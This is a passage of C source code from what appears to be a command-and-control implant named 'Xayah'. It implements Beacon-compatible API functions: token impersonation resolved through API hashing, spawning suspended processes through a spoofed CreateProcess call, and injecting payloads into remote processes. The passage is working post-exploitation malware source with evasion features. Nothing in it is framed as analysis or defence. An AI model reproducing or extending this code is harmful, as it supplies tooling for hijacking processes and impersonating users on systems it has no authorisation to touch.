    va_list args   = { 0 };
    int     length = 0;

    if ( ! format || ! fmt || ! Instance->Win32.vsnprintf )
        return;

    va_start( args, fmt );
    length = Instance->Win32.vsnprintf( NULL, 0, fmt, args );
    va_end( args );

    if ( length <= 0 ) return;
    if ( format->length + length > format->size )
        return;

    va_start( args, fmt );
    Instance->Win32.vsnprintf( format->buffer, length + 1, fmt, args );
    va_end( args );

    format->length += length;
    format->buffer += length;
}

XAYAH char* BeaconFormatToString(
    IN  PFORMAT format,
    OUT int*    size
) {
    *size = format->length;
    return format->original;
}

XAYAH VOID BeaconFormatInt(
    IN PFORMAT format,
    IN int     value
) {
    UINT32 Int32 = value;
    UINT32 Data  = 0;

    if ( format->length + 4 > format->size )
        return;

    Data = swap_endianess( Int32 );
    MemCopy( format->buffer, &Data, 4 );

    format->length += 4;
    format->buffer += 4;
}

typedef BOOL (WINAPI *FN_ImpersonateLoggedOnUser)( HANDLE );
typedef BOOL (WINAPI *FN_RevertToSelf)( VOID );
typedef DWORD (WINAPI *FN_GetProcessId)( HANDLE );

static XAYAH VOID BeaconCopySpawnPath( BOOL x86, PCHAR Buf, INT Len )
{
    PCHAR path;

    (void)x86;
    if ( ! Buf || Len <= 0 )
        return;
    path = XStrDup( XS_SPAWN_DEFAULT );
    if ( ! path )
        return;
    {
        SIZE_T n = StringLengthA( path );
        if ( (INT)n >= Len )
            n = (SIZE_T)Len - 1;
        MemCopy( Buf, path, n );
        Buf[ n ] = '\0';
        RtlSecureZeroMemory( path, (UINT32)StringLengthA( path ) );
        NtHeapFree( path );
    }
}

XAYAH BOOL BeaconUseToken(
    IN HANDLE token
) {
    NAMESPACE_XAYAH
    FN_ImpersonateLoggedOnUser impersonate;

    if ( ! token || ! Instance->Modules.Advapi32 )
        return FALSE;
    impersonate = (FN_ImpersonateLoggedOnUser)LdrFunction(
        Instance->Modules.Advapi32, HASH_IMPERSONATELOGGEDONUSER );
    if ( ! impersonate )
        return FALSE;
    return impersonate( token );
}

XAYAH VOID BeaconRevertToken(
    IN VOID
) {
    NAMESPACE_XAYAH
    FN_RevertToSelf revert;

    if ( ! Instance->Modules.Advapi32 )
        return;
    revert = (FN_RevertToSelf)LdrFunction(
        Instance->Modules.Advapi32, HASH_REVERTTOSELF );
    if ( revert )
        revert();
}

XAYAH VOID BeaconGetSpawnTo(
    IN  BOOL  x86,
    OUT char* buffer,
    IN  int   length
) {
    BeaconCopySpawnPath( x86, buffer, length );
}

XAYAH BOOL BeaconSpawnTemporaryProcess(
    IN  BOOL                 x86,
    IN  BOOL                 ignoreToken,
    OUT STARTUPINFO*         sInfo,
    OUT PROCESS_INFORMATION* pInfo
) {
    NAMESPACE_XAYAH
    CHAR path[ MAX_PATH ];
    BOOL ok = FALSE;

    (void)ignoreToken;
    if ( ! sInfo || ! pInfo )
        return FALSE;

    MemSet( path, 0, sizeof( path ) );
    BeaconCopySpawnPath( x86, path, (INT)sizeof( path ) );
    if ( path[ 0 ] == '\0' )
        return FALSE;

    MemSet( sInfo, 0, sizeof( STARTUPINFOA ) );
    sInfo->cb = sizeof( STARTUPINFOA );
    MemSet( pInfo, 0, sizeof( PROCESS_INFORMATION ) );

    ok = SpoofCreateProcessA(
        path, NULL, NULL, NULL, FALSE,
        CREATE_SUSPENDED | CREATE_NO_WINDOW,
        NULL, NULL, sInfo, pInfo );
    return ok;
}

XAYAH VOID BeaconInjectProcess(
    IN HANDLE hProc,
    IN int    pid,
    IN char*  payload,
    IN int    p_len,
    IN int    p_offset,
    IN char*  arg,
    IN int    a_len
) {
    NAMESPACE_XAYAH
    DWORD                 targetPid = (DWORD)pid;
    FN_GetProcessId       getPid;
    DWORD                 status;

    if ( ! payload || p_len <= 0 || p_offset < 0 || p_offset >= p_len )
        return;

    if ( targetPid == 0 && hProc && Instance->Modules.Kernel32 ) {
        getPid = (FN_GetProcessId)LdrFunction(
            Instance->Modules.Kernel32, HASH_GETPROCESSID );
        if ( getPid )
            targetPid = getPid( hProc );
    }
    if ( targetPid == 0 )
        return;

    status = InjectRemote(
        targetPid, TRUE,
        payload, (SIZE_T)p_len, (UINT64)p_offset,
        arg, (SIZE_T)a_len, 0 );
    if ( status != 0 )
        TransmitPrintf( XAYAH_CB_ERROR, "BeaconInjectProcess failed", 26 );
}

XAYAH VOID BeaconInjectTemporaryProcess(
    OUT PROCESS_INFORMATION* pInfo,
    IN  char*                payload,
    IN  int                  p_len,
    IN  int                  p_offset,
    IN  char*                arg,
    IN  int                  a_len
) {
    NAMESPACE_XAYAH
    DWORD status;

    if ( ! pInfo || ! payload || p_len <= 0 || p_offset < 0 || p_offset >= p_len )
        return;

    status = InjectRemote(
        pInfo->dwProcessId, TRUE,
        payload, (SIZE_T)p_len, (UINT64)p_offset,
        arg, (SIZE_T)a_len, 0 );
    if ( status != 0 ) {
        TransmitPrintf( XAYAH_CB_ERROR, "BeaconInjectTemporaryProcess failed", 35 );
        Instance->Win32.TerminateProcess( pInfo->hProcess, 1 );
        return;
    }
    if ( Instance->Win32.ResumeThread )
        Instance->Win32.ResumeThread( pInfo->hThread );
}

XAYAH VOID BeaconCleanupProcess(
    IN PROCESS_INFORMATION* pInfo
) {
    NAMESPACE_XAYAH

    if ( ! pInfo )
        return;
    if ( pInfo->hThread )
        Instance->Win32.CloseHandle( pInfo->hThread );
    if ( pInfo->hProcess )
        Instance->Win32.CloseHandle( pInfo->hProcess );
    pInfo->hThread  = NULL;
    pInfo->hProcess = NULL;
}

XAYAH BOOL toWideChar(
    IN  char*    src,
    OUT wchar_t* dst,
    IN  int      max
) {
    INT i = 0;

    if ( ! src || ! dst || max <= 0 )
        return FALSE;
    while ( src[ i ] && i < max - 1 ) {
        dst[ i ] = (WCHAR)(UCHAR)src[ i ];
        i++;
    }
    dst[ i ] = L'\0';
    return TRUE;
}